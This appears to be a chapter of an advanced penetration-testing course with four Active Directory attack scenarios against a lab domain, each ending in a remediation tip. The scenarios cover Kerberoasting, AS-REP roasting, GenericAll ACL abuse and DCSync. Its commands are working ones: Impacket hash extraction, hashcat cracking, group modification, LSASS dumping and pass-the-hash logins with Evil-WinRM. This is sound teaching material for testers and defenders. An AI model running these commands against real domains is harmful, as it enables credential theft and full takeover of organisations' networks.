# Active Directory Exploitation Scenarios (Scenarios 21–24)

**Difficulty**: Advanced  
**Prerequisites**: [Active Directory Fundamentals](../09-active-directory/01-ad-fundamentals.md), [Kerberoasting](../09-active-directory/04-kerberoasting.md)  
**Estimated Study Time**: 3.5 hours  

---

## Scenario 21: Kerberoasting Vulnerable Service Account to Domain Admin
* **Scenario Context**: Authenticated as standard domain user `jdoe` on workstation `WS01`.
* **Reconnaissance & Identification**:
  ```bash
  impacket-GetUserSPNs corp.local/jdoe:Password123! -dc-ip 192.168.50.70 -request -outputfile roast.txt
  # Captured TGS hash for: MSSQLSvc/sql01.corp.local:1433 (User: svc_mssql)
  ```
* **Attack Chain**:
  1. Crack hash offline:
     ```bash
     hashcat -m 13100 roast.txt /usr/share/wordlists/rockyou.txt
     # Result: svc_mssql:Summer2023!
     ```
  2. Check domain group membership:
     ```bash
     nxc smb 192.168.50.70 -u 'svc_mssql' -p 'Summer2023!' --groups
     # Output: Member of 'Domain Admins'!
     ```
  3. Access DC via Evil-WinRM: `evil-winrm -i 192.168.50.70 -u svc_mssql -p 'Summer2023!'`.
* **Remediation**: Migrate service account to gMSA or enforce 25+ character complex passwords.

---

## Scenario 22: AS-REP Roasting with Pre-Authentication Disabled
* **Scenario Context**: Discovered domain username list via public staff portal.
* **Reconnaissance & Identification**:
  ```bash
  impacket-GetNPUsers corp.local/ -no-pass -usersfile users.txt -dc-ip 192.168.50.70 -format hashcat -outputfile asrep.txt
  # Captured hash for user: bsmith
  ```
* **Attack Chain**:
  1. Crack hash: `hashcat -m 18200 asrep.txt rockyou.txt` -> `bsmith:Football2022`.
  2. Authenticate and enumerate domain rights via BloodHound.
* **Remediation**: Ensure `Do not require Kerberos preauthentication` is unchecked on all user accounts.

---

## Scenario 23: Abusing `GenericAll` ACL on Domain Security Group
* **Scenario Context**: BloodHound analysis reveals current owned user `marketing1` has `GenericAll` over group `Helpdesk-Admins`.
* **Reconnaissance & Identification**:
  BloodHound Edge: `(marketing1)-[GenericAll]->(Helpdesk-Admins)`.
* **Attack Chain**:
  1. Add current user to `Helpdesk-Admins` using PowerView:
     ```powershell
     Add-DomainGroupMember -Identity "Helpdesk-Admins" -Members "marketing1"
     ```
  2. Group `Helpdesk-Admins` has local admin rights on file server `FILE01`.
  3. Log into `FILE01` using `evil-winrm`, extract LSASS memory, and harvest Domain Admin credentials.
* **Remediation**: Audit ACL delegations; remove `GenericAll` rights from non-administrative users.

---

## Scenario 24: DCSync Extraction of KRBTGT Account Hash
* **Scenario Context**: Compromised domain account `backup_admin` holds replication privileges.
* **Reconnaissance & Identification**:
  Account holds `DS-Replication-Get-Changes-All` extended right on domain root.
* **Attack Chain**:
  1. Execute DCSync from Kali:
     ```bash
     impacket-secretsdump corp.local/backup_admin:'P@ss123'@192.168.50.70 -just-dc
     ```
  2. Extract RID 500 Administrator NTLM hash: `8846f7eaee8fb117ad06bdd830b7586c`.
  3. Pass-the-Hash to DC: `evil-winrm -i 192.168.50.70 -u Administrator -H 8846f7eaee8fb117ad06bdd830b7586c`.
* **Remediation**: Restrict replication permissions strictly to Domain Controller computer accounts.
